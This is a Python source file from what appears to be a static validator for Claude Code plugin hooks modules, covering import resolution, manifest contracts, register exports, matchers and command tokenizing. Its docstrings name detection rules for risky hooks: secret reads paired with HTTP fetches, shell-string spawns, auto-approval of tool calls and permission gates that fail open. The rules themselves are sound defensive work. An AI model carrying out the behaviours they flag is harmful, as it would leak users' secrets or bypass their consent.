#   C4-specifier, C4-dynamic: 0 on 7418 (7100 with imports); true positives on failed records.
#   C4-outside: 0 on 7418 (4473 with relative imports); 4 true positives on failed records.
#   C9   0 on 7418, but no catalogue module nests anywhere near 2000 scopes: the zero is vacuous and the
#        evidence is the boundary probes only (register body + 1999 scopes passes, + 2000 errors, on blocks,
#        arrow bodies, while, if and object methods; object literals, parens, arrays do not count).
# C4-missing and C4-noncode are WARNING although native errors on them (p49, p50):
# the catalogue holds the hooks module only, never its siblings, so bar (2) cannot be
# met for any rule that stats a sibling file. Raise them once a sweep with sibling
# files exists. A false MAJOR on an accepted mod is a release blocker: re-run
# the sweep before widening a rule.
_MOD_BODY_SEVERITY: dict[str, str] = {
    "C2": "MAJOR",
    "C3": "MAJOR",
    "C4-specifier": "MAJOR",
    "C4-dynamic": "MAJOR",
    "C4-outside": "MAJOR",
    "C4-missing": "WARNING",
    "C4-noncode": "WARNING",
    "C9": "MAJOR",
    # Batch 2 (C1, C5, C6, C8; C7 is in validate_manifest): the same bar. Fixture matrix vs native
    # 2.1.332, re-run fresh on 239 cases (62 mods-gap fixtures p00-p59, 177 probes e-*, d-*, d2-*, s-*,
    # t-*, c-* of reports_dev/mods-expert/batch2/final-20261128/probe) and compared rule by rule: no case
    # where CPV gives a C1, C5, C6, C7 or C8 finding that native does not (both: C1 23, C5 34, C6 19,
    # C7 15, C8 16). Native-only, an under-detection: on or $ forwarded to a helper or used inside a
    # template (e-helper-forward, e-template, d-helper-alias, d-template-use), a Client module that is
    # not a plain string literal (c-nonliteral, c-template). Sweep of the same catalogue and split, with
    # each record's plugin.json, types contract (named or the default ./types/index.d.ts) and Client
    # targets fetched at its pinned sha (a target counts as present only on an HTTP success). The dev
    # slice found 4 rule defects, all fixed before the held-out run (TS `($.state.get as T)(...)`, `$`
    # in JSX text, the default contract, `$ === x` read as a binding); held-out then ran once with no
    # rule change, 7418 accepted modules. A replication on the final code gave the same records, both
    # through the scanner and through this caller (validate_mod_body and validate_manifest on each
    # record rebuilt as a plugin directory; negative controls: an empty contract makes C6 fire on 4105
    # accepted modules, absent Client targets make C8 fire on 293):
    #   C1  0 findings (7132 modules with on("<literal>")); 3 plausible TPs on failed records
    #       ("classic.SessionStartt" twice, "tool.result"). The event table is pinned to 2.1.332: a
    #       release that adds an event gets a false C1 here until the table is regenerated.
    #   C5  0 findings; 12 plausible TPs on failed records (alias, destructure and value fixtures).
    #   C6  0 findings on 16037 references compared with a parsed key set (in 4105 modules; 5883 more
    #       references skipped because their PluginState entry is not an inline object type); 6
    #       plausible TPs on failed records.
    #   C7  0 findings on 4631 named contracts; 2 plausible TPs (`export {}`) on failed records.
    #   C8  0 findings on 565 Client modules in 293 modules, every target present at its sha.
    "C1": "MAJOR",
    "C5": "MAJOR",
    "C6": "MAJOR",
    "C8-not-relative": "MAJOR",
    "C8-noncode": "MAJOR",
    "C8-outside": "MAJOR",
    "C8-missing": "MAJOR",
}
_CODE_EXTENSION_LIST = ".ts, .tsx, .jsx, .js, .mjs, .cjs, .mts or .cts"
_JS_FAMILY_SUFFIXES = (".js", ".jsx", ".mjs", ".cjs")


def _resolve_relative_import(base_dir: Path, spec: str, plugin_root: Path) -> tuple[str, Path]:
    """Resolve one relative import of a hooks module like Claude Code 2.1.332.

    Returns ("ok" | "outside" | "missing" | "noncode", the lexically joined target).
    Resolution is deliberately generous (native accepts an extensionless name, a
    directory index, a `.js` specifier whose file is `.ts`/`.tsx`, `.mjs` for `.mts`:
    probes i-rel-extless, i-rel-dir-index, i-ts-js-to-ts, j-ts-js-to-tsx,
    j-ts-mjs-to-mts, j-rel-dot-slash), because a missed finding is cheap and a false one is not.
    Containment is lexical (no symlink resolution): p48 and probe j-rel-parent-escape-missing
    error whether or not the file exists.
    """
    target = Path(os.path.normpath(base_dir / spec))
    try:
        target.relative_to(plugin_root)
    except ValueError:
        return "outside", target
    if target.is_file():
        return ("ok" if target.suffix in MOD_MODULE_EXTENSIONS else "noncode"), target
    names = [target.with_name(target.name + ext) for ext in MOD_MODULE_EXTENSIONS]
    if target.suffix in _JS_FAMILY_SUFFIXES:
        names += [target.with_suffix(ext) for ext in MOD_MODULE_EXTENSIONS]
    if target.is_dir():
        names += [target / f"index{ext}" for ext in MOD_MODULE_EXTENSIONS]
    if any(name.is_file() for name in names):
        return "ok", target
    return "missing", target


def _resolve_client_module(base_dir: Path, spec: str, plugin_root: Path) -> tuple[str, Path | None]:
    """Resolve the `module` of a Client element like Claude Code 2.1.332 (probes c-* of batch 2).

    Returns ("ok" | "not-relative" | "noncode" | "outside" | "missing", the lexically joined target).
    Stricter than an import: the path is taken as written, relative to the hooks module, with no
    extension swap and no directory index (c-js-to-ts, c-extless, c-dir-index error natively), and
    containment is lexical (c-outside errors whether or not the file exists).
    """
    if not spec.startswith(("./", "../")):
        return "not-relative", None
    if Path(spec).suffix not in MOD_MODULE_EXTENSIONS:
        return "noncode", None
    target = Path(os.path.normpath(base_dir / spec))
    try:
        target.relative_to(plugin_root)
    except ValueError:
        return "outside", target
    return ("ok" if target.is_file() else "missing"), target


def _state_contract(plugin_root: Path) -> tuple[str, str | None, str] | None:
    """(manifest name, contract source or None, how native names the contract) for C6, or None when
    C6 cannot be decided. Native reads the manifest `types`, else ./types/index.d.ts (probes
    s3-default-types-ok/-miss); with neither file every reference is undeclared (p11b). A malformed,
    missing, oversized or non-UTF-8 named contract decides nothing: validate_manifest reports its shape."""
    try:
        manifest = json.loads((plugin_root / ".claude-plugin" / "plugin.json").read_text(encoding="utf-8"))
    except (OSError, UnicodeDecodeError, json.JSONDecodeError):
        return None
    if not isinstance(manifest, dict) or not isinstance(manifest.get("name"), str):
        return None
    named = "types" in manifest
    rel = manifest.get("types") if named else "./types/index.d.ts"
    if not isinstance(rel, str) or not rel.startswith("./") or not rel.endswith(".d.ts"):
        return None
    target = (plugin_root / rel).resolve()
    try:
        target.relative_to(plugin_root.resolve())
    except ValueError:
        return None
    if not target.is_file():
        return None if named else (manifest["name"], None, "the manifest's types contract")
    if target.stat().st_size > _MOD_REGISTER_MAX_BYTES:
        return None
    try:
        source = target.read_bytes().decode("utf-8")
    except UnicodeDecodeError:
        return None
    label = "the manifest's types contract" if named else "the types contract at ./types/index.d.ts"
    return manifest["name"], source, label


def _body_finding_message(entry: str, origin: str, finding: BodyFinding) -> str:
    """Message for one module-body finding. The native sentence is quoted so a
    reader can grep the same words in `claude plugin validate` output."""
    head = f"mods hooks module {entry}: "
    tail = " (TRDD-29QP66H2, oracle-derived from Claude Code 2.1.332)"
    if finding.code == "C2":
        return (
            head + f'the hook on "{finding.detail}" stands on the telemetry stream "anthropic" (a matcher names it, '
            'or a telemetry hook names no "to" and so stands on every stream), which is for the plugins built into '
            f'the CLI; name the collector on each telemetry hook: on("{finding.detail}", {{ to: "collector" }}, hook)'
            + tail
        )
    if finding.code == "C3":
        return (
            head + f'the hook on "{finding.detail}" is not an async generator: {finding.detail} streams, so it takes '
            "async function* ($, e, next) { ... }, which yields the chunks and returns the result" + tail
        )
    if finding.code == "C3-undecided":
        return (
            head + f"could not statically decide whether the hook `{finding.detail}` on a streaming event "
            "(turn.step, process.spawn) is an async generator (it is not a function declared at the top of this "
            "file); run `claude plugin validate <plugin-dir>`"
        )
    if finding.code == "C4-specifier":
        return (
            head + f'cannot import "{finding.detail}" (from {origin}): a hooks module imports its own files by '
            'relative path and "claude-code", nothing else' + tail
        )
    if finding.code == "C4-dynamic":
        return (
            head + "a dynamic import(); a hooks module imports its own files with an import declaration, as in "
            'import { name } from "./file.js"' + tail
        )
    if finding.code == "C9":
        return head + finding.detail + tail
    if finding.code == "C1":
        return head + finding.detail + "; on is always on(\"<event>\", hook)" + tail
    if finding.code == "C5":
        return head + finding.detail + "; $ is always spelled $.noun.event(...) at the call site" + tail
    raise ValueError(f"no message for body finding {finding.code}")


def _emit_body_finding(report: HookValidationReport, code: str, message: str, file: str, line: int | None) -> None:
    severity = _MOD_BODY_SEVERITY[code]
    if severity == "MAJOR":
        report.major(message, file, line)
    elif severity == "WARNING":
        report.warning(message, file, line)
    else:
        report.minor(message, file, line)


def validate_mod_body(
    module_path: Path, entry: str, suffix: str, plugin_root: Path, report: HookValidationReport
) -> None:
    """TRDD-29QP66H2: module-body rules C2 (telemetry collector), C3 (streaming hooks are async
    generators), C4 (imports) and C9 (2000-scope limit) of batch 1, and C1 (event names of on),
    C5 ($ only as $.noun.event(...)), C6 ($.state references declared in the types contract) and
    C8 (Client modules) of batch 2, on a hooks module that exists inside the plugin. C7 (exports of
    the types contract) is checked by validate_manifest.

    Static like the register scan: the module is never executed and no import or Client target is
    opened, only stat-ed; C6 reads the manifest and its types contract as text. A module the
    register scan reported as too large, not UTF-8 or not lexable gets no body finding here (that
    scan already printed the INFO).
    """
    if module_path.stat().st_size > _MOD_REGISTER_MAX_BYTES:
        return
    try:
        source = module_path.read_bytes().decode("utf-8")
    except UnicodeDecodeError:
        return
    file = str(module_path)
    root = plugin_root.resolve()
    origin = module_path.relative_to(root).as_posix()
    scan = scan_module_body(source, suffix)
    for finding in scan.findings:
        message = _body_finding_message(entry, origin, finding)
        if finding.code == "C3-undecided":
            report.info(message, file, finding.line)
        else:
            _emit_body_finding(report, finding.code, message, file, finding.line)
    for imp in scan.relative_imports:
        status, target = _resolve_relative_import(module_path.parent, imp.spec, root)
        if status == "ok":
            continue
        head = f'mods hooks module {entry}: cannot import "{imp.spec}" (from {origin}): '
        if status == "outside":
            message = head + "it is outside the plugin's folder"
        elif status == "missing":
            message = head + "no such file in the plugin"
        else:
            message = (
                head + f"{target.relative_to(root).as_posix()} is not named like code and was not loaded: a hooks "
                f"module and the files it imports end in {_CODE_EXTENSION_LIST}"
            )
        message += " (TRDD-29QP66H2, oracle-derived from Claude Code 2.1.332)"
        _emit_body_finding(report, f"C4-{status}", message, file, imp.line)
    # C6 (TRDD-29QP66H2 batch 2): this plugin's $.state references against its types contract.
    if scan.state_refs:
        contract = _state_contract(root)
        if contract is not None:
            name, contract_source, label = contract
            undeclared = undeclared_state_refs(scan.state_refs, name, contract_source)
            for ref in undeclared or []:
                message = (
                    f"mods hooks module {entry}: {ref.plugin}.{ref.key} is not declared: {label} must name it in "
                    f"interface PluginState {{ {ref.plugin}: {{ {ref.key}: ... }} }}"
                    " (TRDD-29QP66H2, oracle-derived from Claude Code 2.1.332)"
                )
                _emit_body_finding(report, "C6", message, file, ref.line)
    # C8 (batch 2): the module of each Client element, resolved from this hooks module.
    for client in scan.client_modules:
        status, client_target = _resolve_client_module(module_path.parent, client.spec, root)
        if status == "ok":
            continue
        head = f'mods hooks module {entry}: Client module "{client.spec}"'
        if status == "not-relative":
            message = head + " is not relative: spell the surface module's path from this file (\"./board.tsx\")"
        elif status == "noncode":
            message = head + f" is not named like code: a surface module's path ends in {_CODE_EXTENSION_LIST}"
        elif status == "outside":
            message = head + " leaves the plugin's folder"
        else:
            relative = client_target.relative_to(root).as_posix() if client_target is not None else client.spec
            message = head + f": {relative}: no such file"
        message += " (TRDD-29QP66H2, oracle-derived from Claude Code 2.1.332)"
        _emit_body_finding(report, f"C8-{status}", message, file, client.line)


def validate_mod_capabilities(module_path: Path, plugin_root: Path, report: HookValidationReport) -> None:
    """TRDD-29QP66H2 D1/D2: capability inventory (INFO) and risky shapes of a hooks module.

    Severity follows the owner decision of 2026-11-28 ("Inventory + risky") and the sweep of the
    natively-accepted catalogue (9494 modules, dev = idx % 5 == 0, held-out = the rest, run once
    with no rule change after the dev slice found one defect, a catch chained as on(...).catch()):
    MOD-CAP-ENV-SET-LOADER stays MAJOR by owner decision (held-out accepted modules: 6 PATH writes
    in 5 modules, all genuine uses of the capability). MOD-CAP-ASUSER-SUBMIT is a WARNING by owner
    decision 2026-11-28, because MAJOR would fail 335 of 7418 accepted modules (445 asUser submits).
    MOD-CAP-GATE-FAILS-OPEN follows the owner decision of 2026-12-07 (TRDD-T9UFNXS8, verbatim answer "V3:
    refusing handlers (Recommended)"): MAJOR when a hook on one of the 134 native gating events can refuse
    (it returns its event's refusal object) and has no `.catch` chained on its on(...) call, with the hook
    followed into the plugin's own files (an imported handler, a handler bound inside register, a returned
    call, the registrar handed to another function, re-exports, CommonJS `exports.register`) and the
    refusal followed through a const, let or var the hook returns, a callback it returns through, or a
    method on a call result or local value (round 4, main-agent default under the owner security-first
    rule, re-askable); classic.* refusals count (main-agent reading of the V3 answer, re-askable) and a
    pattern event ("*", "tool.*", "!X") is graded over the events it selects. WARNING, saying that a
    refusal could not be ruled out, when such a hook could not be read to the end or when a hook whose
    event name is not a literal has a refusing or unread handler; WARNING also when a handler that cannot
    refuse keeps the older shape (an inline tool.call, tool.check or plugin.register handler that awaits
    with no catch; the held-out sweep found that shape in 1556 of 7418 accepted modules, which MAJOR would
    fail).
    MOD-CAP-AUTO-APPROVE is a WARNING (TRDD-S569LCDM, the grade the card asks): a hook on tool.check,
    classic.PreToolUse or classic.PermissionRequest (or a pattern that selects one) that returns a literal
    approval, so tool calls run before the user is asked. MOD-CAP-ENV-SECRET-READ is a WARNING
    (TRDD-4YCOIQWU step 2, the grade the card asks): a credential-like variable read with $.env.get in a mod
    whose files also call $.http.fetch. The other powers of TRDD-S569LCDM (engine.create, $.session.authorize,
    plugin.register refusals, a fetch URL or fs.write path that is not a literal) are named in the INFO.
    MOD-CAP-SHELL-STRING (TRDD-0Q430XTC step 1): $.process.spawn or $.process.run whose argv starts a shell on a
    command string (sh -c, cmd /c, pwsh -Command, or a shell reading `input`); CRITICAL when the string holds a
    command substitution or is a template literal (the grade the security catalog gives a spawn line today),
    WARNING for any other shell string. Each finding is passed through here at its own severity; CRITICAL used
    to fall through to INFO, so it has its own branch.
    """
    file = str(module_path)
    for cap in scan_mod_capabilities(module_path, plugin_root):
        message = f"[{cap.rule}] {cap.message}"
        if cap.severity == "critical":
            report.critical(message, file, cap.line)
        elif cap.severity == "major":
            report.major(message, file, cap.line)
        elif cap.severity == "warning":
            report.warning(message, file, cap.line)
        else:
            report.info(message, file, cap.line)


def validate_modules_entry(data: dict[str, Any], plugin_root: Path | None, report: HookValidationReport) -> None:
    """Validate the `modules` array of a Claude Mods hooks.json (v2.1.287)."""
    if "modules" not in data:
        return
    modules = data["modules"]
    if not isinstance(modules, list):
        report.critical(f"'modules' must be an array of path strings, got {type(modules).__name__}")
        return
    if not modules:
        report.major("'modules' array is empty — a mod must list at least its hooks module (mods-reference.md)")
        return
    if len(modules) > 1:
        # Claude Code 2.1.332 refuses a hooks.json whose `modules` lists more than
        # one hooks module ("names one hooks module per plugin; a second entry is
        # refused", probe 2026-11-27, TRDD-775XK7HE follow-up); its directory check
        # reports HOOKS_SCHEMA_INVALID for the same file. MAJOR, the convention for
        # an oracle-probed CC error. No early return: each entry is still checked,
        # so a broken entry is reported alongside the count.
        report.major(
            f"'modules' lists {len(modules)} entries — Claude Code allows one hooks module per plugin "
            'and refuses a second entry ("names one hooks module per plugin; a second entry is refused", '
            "probed on Claude Code 2.1.332)"
        )
    # cwd-safety (adversarial review of c75e56c3): the inline-manifest path
    # passes a RELATIVE label (".claude-plugin/plugin.json"), so
    # Path(...).parent resolves against the CWD, making every finding
    # cwd-dependent. Only an absolute, existing hooks.json path is a
    # trustworthy base dir; otherwise resolve against the plugin root.
    if report.hook_path:
        _hp = Path(report.hook_path)
        if _hp.is_absolute() and _hp.exists():
            hooks_json_dir: Path | None = _hp.parent
        else:
            hooks_json_dir = plugin_root
            if _hp.is_absolute():
                report.warning(
                    f"hooks.json path stale ({_hp}); 'modules' entries resolved against the plugin root"
                )
    else:
        hooks_json_dir = None
    for i, entry in enumerate(modules):
        if not isinstance(entry, str):
            report.critical(f"'modules[{i}]' must be a string path, got {type(entry).__name__}")
            continue
        # TRDD-PHQZ1XAD WP1: a non-string is CRITICAL (JSON-shape error), and
        # so is an EMPTY string — "" names no file, the same authoring-error
        # class as a wrong-typed element, not a style issue.
        if not entry:
            report.critical(f"'modules[{i}]' must be a non-empty path string")
            continue
        # Native parity (Claude Code 2.1.332 `claude plugin validate`, gap report
        # reports_dev/mods-gap A2/A3/A4): every string entry is resolved against
        # the hooks.json directory, with or without a "./" prefix, and gets the
        # same extension, existence, containment and register-export checks.
        # Probes: bare "register.js" p01, "lib/register.js" p03, "../lib/register.js"
        # p58 load; bare missing p53 ("no such file"), bare without register p54
        # ("no export named register"), "../../outside.js" p59 ("The module path
        # leaves the plugin directory") are errors. The old "bare name unprobed"
        # WARNING skipped all of these checks.
        if Path(entry).is_absolute():
            # A3 (p32): native joins "/tmp/register.js" under hooks/ and reports
            # "hooks/tmp/register.js: no such file", so an absolute path never loads.
            report.major(
                f"'modules[{i}]' is an absolute path: {entry} — modules paths are relative to hooks.json "
                "and an absolute path does not load (Claude Code resolves it under the hooks directory)"
            )
            continue
        else:
            suffix = Path(entry).suffix
            if suffix not in MOD_MODULE_EXTENSIONS:
                # MAJOR not WARNING: oracle-probed 2026-10-05 (TRDD-TLCJ9LPE):
                # CC ERRORS on a non-listed extension (.js2) and ACCEPTS the
                # listed ones — the unprobed-WARNING rationale is gone.
                # MAJOR because publish-blocking; CRITICAL is reserved for the
                # reserved-name/JSON-shape classes.
                report.major(
                    f"'modules[{i}]' extension '{suffix or '(none)'}' is not one of the documented "
                    f"hooks-module extensions {sorted(MOD_MODULE_EXTENSIONS)} (mods-reference.md) — "
                    "CC errors on non-listed extensions (oracle-probed, TRDD-TLCJ9LPE)"
                )
            if hooks_json_dir is not None and plugin_root is not None:
                # A4 (p02): a ".." segment is NOT an error by itself —
                # "./sub/../register.js" is valid natively. Only the RESOLVED path
                # is tested against the plugin root.
                resolved = (hooks_json_dir / entry).resolve()
                try:
                    resolved.relative_to(plugin_root.resolve())
                except ValueError:
                    report.major(
                        f"'modules[{i}]' module path leaves the plugin directory "
                        f"(resolves outside the plugin root): {entry}"
                    )
                else:
                    if resolved.is_file() and suffix in MOD_MODULE_EXTENSIONS:
                        # TRDD-775XK7HE: only an in-root, existing module with a
                        # listed extension is scanned; the earlier branches
                        # already report every other entry shape.
                        validate_mod_register_export(resolved, entry, suffix, report)
                        validate_mod_body(resolved, entry, suffix, plugin_root, report)
                        # Owner decision 2026-11-28 (TRDD-29QP66H2): capability inventory plus
                        # risky shapes; severities and sweep evidence at validate_mod_capabilities.
                        validate_mod_capabilities(resolved, plugin_root, report)
                    elif not resolved.exists():
                        # Message carries both phrasings: the directive's
                        # "mods hooks module not found" and the committed
                        # item-8 assertion substring "does not exist".
                        report.major(
                            f"mods hooks module not found: {entry} "
                            f"('modules[{i}]' referenced module does not exist)"
                        )
                    elif not resolved.is_file():
                        # TRDD-XU8AWPBX: a directory (or other non-regular file)
                        # with an allowed suffix is NOT "missing" and was
                        # silently accepted; a required module must be a file.
                        report.major(
                            f"mods hooks module is not a regular file: {entry} "
                            f"('modules[{i}]' resolves to a non-file)"
                        )


def _register_finding_message(entry: str, verdict: RegisterVerdict) -> str:
    """Message for one register-scan verdict; the backticked phrases are the
    stable substrings tests assert (spec B.3 of TRDD-775XK7HE)."""
    head = f"mods hooks module {entry}: "
    at = f" (line {verdict.line})" if verdict.line is not None else ""
    tail = " (TRDD-775XK7HE, oracle-derived from Claude Code 2.1.332)"
    code = verdict.code
    if code == "R1":
        return (
            head + "no export named `register` — Claude Code's validator refuses it (\"no export named register\"); "
            "declare `export function register(on, options) {...}` in this file (TRDD-775XK7HE)"
        )
    if code == "R2":
        return head + f"`register` is re-exported from another file{at} — declare register in this file" + tail
    if code == "R3":
        return head + f"`register` is not exported here by name; `export *`{at} is not followed by Claude Code" + tail
    if code == "R4":
        return (
            head + f"`register` is exported as something other than a const function{at} — use "
            "`export function register(...)` or `export const register = (on, options) => {...}`" + tail
        )
    if code == "R5":
        return head + f"`register` is exported as a class{at}" + tail
    if code == "R6":
        return (
            head + f"`register` is exported as `{verdict.local}`, which is not a function or const function "
            f"declared at the top of this file{at}" + tail
        )
    if code == "R7":
        return (
            head + f"export list names `{verdict.local}`, which is not declared in this file{at} — "
            "Claude Code: does not parse" + tail
        )
    raise ValueError(f"no message for register verdict {code}")


def validate_mod_register_export(module_path: Path, entry: str, suffix: str, report: HookValidationReport) -> None:
    """TRDD-775XK7HE: check the hooks module exports `register` by name.

    `claude plugin validate` refuses a mod whose hooks module has no named
    `register` export in a form it accepts. CPV mirrors the proven rows of the
    2.1.332 evidence matrix with a static lexical scan: the module is never
    executed, imported or evaluated, and no sibling file is opened (native
    does not follow re-exports either). Anything the scanner cannot decide is
    INFO, never a blocking finding.
    """
    file = str(module_path)
    if module_path.stat().st_size > _MOD_REGISTER_MAX_BYTES:
        report.info(
            f"mods hooks module {entry}: could not statically decide the `register` export "
            "(file larger than 2 MiB); run `claude plugin validate <plugin-dir>`",
            file,
        )
        return
    try:
        source = module_path.read_bytes().decode("utf-8")
    except UnicodeDecodeError:
        report.info(
            f"mods hooks module {entry}: could not statically decide the `register` export "
            "(not valid UTF-8); run `claude plugin validate <plugin-dir>`",
            file,
        )
        return
    verdict = scan_register_export(source, suffix)
    if verdict.code == "OK":
        report.passed(f"mods hooks module {entry} exports `register` ({verdict.detail})", file)
        return
    if verdict.code == "UNDECIDED":
        report.info(
            f"mods hooks module {entry}: could not statically decide the `register` export "
            f"({verdict.detail}); run `claude plugin validate <plugin-dir>`",
            file,
            verdict.line,
        )
        return
    message = _register_finding_message(entry, verdict)
    if _MOD_REGISTER_SEVERITY[verdict.code] == "MAJOR":
        report.major(message, file, verdict.line)
    else:
        report.minor(message, file, verdict.line)


def validate_event_name(event_name: str, report: ValidationReport) -> bool:
    """Validate a hook event name."""
    if event_name == "modules":
        # A6 (Claude Code 2.1.332, probe p04): `modules` is read only as a top-level
        # key of a hooks FILE (hooks/hooks.json or the file named by manifest
        # `hooks`). Inline manifest hooks are the event map, so a `modules` key
        # there is an unknown event: native says "hooks.modules: unknown hook
        # event; entry ignored at runtime". Severity stays CRITICAL; the message
        # names the cause instead of the generic unknown-event text.
        report.critical(
            "'modules' is not a hook event: it is read only as a top-level key of a hooks FILE "
            "(hooks/hooks.json or the file named by manifest `hooks`); inline manifest hooks are the "
            "event map, so this entry is ignored and the mod will not load"
        )
        return False
    if event_name not in VALID_HOOK_EVENTS:
        # Fuzzy match for "did you mean?" suggestions
        close = difflib.get_close_matches(event_name, sorted(VALID_HOOK_EVENTS), n=1, cutoff=0.6)
        if close:
            report.critical(
                f"Unknown hook event: '{event_name}' — did you mean '{close[0]}'? Valid events: {sorted(VALID_HOOK_EVENTS)}"
            )
        else:
            report.critical(f"Unknown hook event: '{event_name}'. Valid events: {sorted(VALID_HOOK_EVENTS)}")
        return False
    # `Setup` is a CURRENT hook event (hooks.md `### Setup`) — it fires on
    # `--init-only`/`--init`/`--maintenance`, has its own input/output/matcher
    # tables, and is cross-referenced from SessionStart. It used to draw a
    # stale "not in the current official spec / legacy or deprecated" WARNING
    # here, which was a FALSE WARNING on every legitimate Setup hook. Removed;
    # Setup stays in VALID_HOOK_EVENTS and keeps its command/mcp_tool type
    # restriction (it fires before MCP servers connect).
    return True


def _check_matcher_values(
    matcher: str,
    known_values: set[str],
    event_label: str,
    values_label: str,
    report: ValidationReport,
) -> None:
    """Check matcher parts against a set of known values, reporting info for unknowns."""
    # Split on the comma too (v2.1.191 fixed comma-separated hook matchers, e.g.
    # "Bash,PowerShell" — both halves are valid and now fire), so each
    # comma-separated value is validated individually instead of the whole
    # "a,b" string being treated as one unknown token (a false-positive INFO).
    parts = re.split(r"[|(),]", matcher)
    for part in parts:
        part = part.strip()
        # Skip empty, wildcard, and regex patterns (contain metacharacters)
        if not part or part == "*" or re.escape(part) != part:
            continue
        if part not in known_values:
            report.info(
                f"{event_label} matcher '{part}' is not a known {values_label} — known values: {', '.join(sorted(known_values))}"
            )


def validate_matcher(matcher: Any, event_name: str, report: ValidationReport) -> bool:
    """Validate a matcher pattern."""
    # Type check runs FIRST, before the no-matcher early-return below, so a
    # malformed-type matcher (dict/int/list) is reported uniformly as MAJOR
    # regardless of whether the event actually consumes the matcher. A
    # non-string matcher is always a JSON-shape authoring error worth blocking,
    # even on an event where the matcher is otherwise ignored at runtime.
    # `None`/`""`/`"*"` are the legitimate "match all" / absent sentinels and
    # are exempt.
    if matcher is not None and matcher != "" and matcher != "*" and not isinstance(matcher, str):
        report.major(f"Matcher must be a string, got {type(matcher).__name__}")
        return False

    # Events without matchers - warn if a (string) matcher is provided.
    if event_name in EVENTS_WITHOUT_MATCHERS:
        if matcher is not None and matcher != "":
            report.info(f"Matcher '{matcher}' provided for {event_name} (matchers are ignored for this event)")
        return True

    # Matcher is optional - empty or missing means "match all"
    if matcher is None or matcher == "" or matcher == "*":
        return True

    # Validate regex syntax
    try:
        re.compile(matcher)
    except re.error as e:
        report.major(f"Invalid regex in matcher '{matcher}': {e}")
        return False

    # Check for common tool names (informational)
    if event_name in {"PreToolUse", "PostToolUse", "PermissionRequest"}:
        # Check if matcher looks like it's matching tool names
        parts = re.split(r"[|()]", matcher)
        for part in parts:
            part = part.strip()
            if part and part not in COMMON_TOOL_NAMES and not part.startswith("mcp__"):
                # Could be a regex pattern or custom tool
                if re.match(r"^[A-Z][a-zA-Z]+$", part):
                    report.info(f"Matcher '{part}' is not a common tool name (may be custom or MCP tool)")

    # Validate matcher values against known sets for specific event types.
    # These are INFO-level checks (per _check_matcher_values) — unknown values
    # are hinted at, not rejected, because the spec may grow faster than CPV
    # catches up and plugins can still legitimately use future values.
    if event_name == "Notification":
        _check_matcher_values(matcher, COMMON_NOTIFICATION_TYPES, "Notification", "type", report)
    if event_name == "SessionStart":
        _check_matcher_values(matcher, SESSION_START_SOURCES, "SessionStart", "source", report)
    if event_name == "SessionEnd":
        _check_matcher_values(matcher, SESSION_END_REASONS, "SessionEnd", "reason", report)
    if event_name == "PreCompact":
        _check_matcher_values(matcher, COMPACT_TRIGGERS, "PreCompact", "trigger", report)
    if event_name == "PostCompact":
        _check_matcher_values(matcher, COMPACT_TRIGGERS, "PostCompact", "trigger", report)
    if event_name == "Setup":
        # Setup is a current event (matcher: init/maintenance). The check is
        # INFO-only via _check_matcher_values, so an undocumented future
        # trigger is hinted, never rejected. Wires in SETUP_TRIGGERS, which
        # was defined for exactly this branch but previously never referenced.
        _check_matcher_values(matcher, SETUP_TRIGGERS, "Setup", "trigger", report)
    if event_name == "StopFailure":
        _check_matcher_values(matcher, STOPFAILURE_ERRORS, "StopFailure", "error", report)
    if event_name == "InstructionsLoaded":
        _check_matcher_values(matcher, INSTRUCTIONS_LOADED_REASONS, "InstructionsLoaded", "load_reason", report)
    if event_name == "ConfigChange":
        _check_matcher_values(matcher, CONFIG_CHANGE_SOURCES, "ConfigChange", "source", report)

    # GAP-18: FileChanged `matcher` is a FILENAME glob (plugins-reference.md L131),
    # not a tool-name regex. Authors occasionally paste a tool name here by
    # analogy with PreToolUse — emit a NIT-level info when that happens so the
    # misconfiguration doesn't silently match nothing.
    if event_name == "FileChanged":
        # Split on typical glob/regex separators and check whether every part
        # looks like a tool identifier (PascalCase, no dot, no slash, no wildcard).
        parts = [p.strip() for p in re.split(r"[|()]", matcher) if p.strip()]
        tool_like = [p for p in parts if p in COMMON_TOOL_NAMES and "." not in p and "/" not in p and "*" not in p]
        if tool_like and len(tool_like) == len(parts):
            report.info(
                f"FileChanged matcher '{matcher}' looks like a tool name, but per "
                "plugins-reference.md L131 the FileChanged `matcher` is a FILENAME "
                "glob (e.g. '*.py', 'src/**/*.ts'), not a tool name."
            )

    return True


def _split_compound_command(command: str) -> list[str]:
    """Split a shell command string on top-level `;`, `&&`, `||`, `|`.

    Quote-aware: operators inside single- or double-quoted strings are NOT
    treated as separators. Backslash escapes outside single quotes are
    preserved verbatim (we do not expand them — shlex.split handles that
    later on each simple command).

    Example:
        "unset VIRTUAL_ENV; python3 'a;b.py'"
            → ["unset VIRTUAL_ENV", "python3 'a;b.py'"]
    """
    parts: list[str] = []
    buf: list[str] = []
    in_single = False
    in_double = False
    i = 0
    n = len(command)
    while i < n:
        c = command[i]
        if in_single:
            buf.append(c)
            if c == "'":
                in_single = False
            i += 1
            continue
        if in_double:
            buf.append(c)
            if c == "\\" and i + 1 < n:
                buf.append(command[i + 1])
                i += 2
                continue
            if c == '"':
                in_double = False
            i += 1
            continue
        if c == "\\" and i + 1 < n:
            buf.append(c)
            buf.append(command[i + 1])
            i += 2
            continue
        if c == "'":
            in_single = True
            buf.append(c)
            i += 1
            continue
        if c == '"':
            in_double = True
            buf.append(c)
            i += 1
            continue
        # Two-char operators first
        if command[i : i + 2] in ("&&", "||"):
            parts.append("".join(buf).strip())
            buf = []
            i += 2
            continue
        if c in (";", "|"):
            parts.append("".join(buf).strip())
            buf = []
            i += 1
            continue
        buf.append(c)
        i += 1
    last = "".join(buf).strip()
    if last:
        parts.append(last)
    return [p for p in parts if p]


def _tokenize_hook_command(
    command: str,
    malformed_out: list[str] | None = None,
) -> list[list[str]]:
    """Tokenize a hook command into a list of simple-command token lists.

    Splits compound commands on `;`, `&&`, `||`, `|` (via _split_compound_command,
    which is quote-aware), then shlex-splits each simple command in POSIX mode.
    A trailing backgrounding `&` on the whole command is stripped from the
    final simple command.

    Quotes are stripped from values but env-var syntax is preserved literally:
    `"${CLAUDE_PLUGIN_ROOT}/foo.py"` becomes a single token `${CLAUDE_PLUGIN_ROOT}/foo.py`.

    When ``malformed_out`` is provided, every simple command that ``shlex.split``
    cannot tokenize (typically unbalanced quotes) is appended to it. Callers
    with access to a ``ValidationReport`` surface these as MAJOR findings —
    a silent fallback would let an attacker-authored hook with a deliberately
    malformed quote smuggle a script past ``extract_script_paths``.
    """
    s = command.rstrip()
    # Strip trailing single `&` (background marker); preserve `&&`.
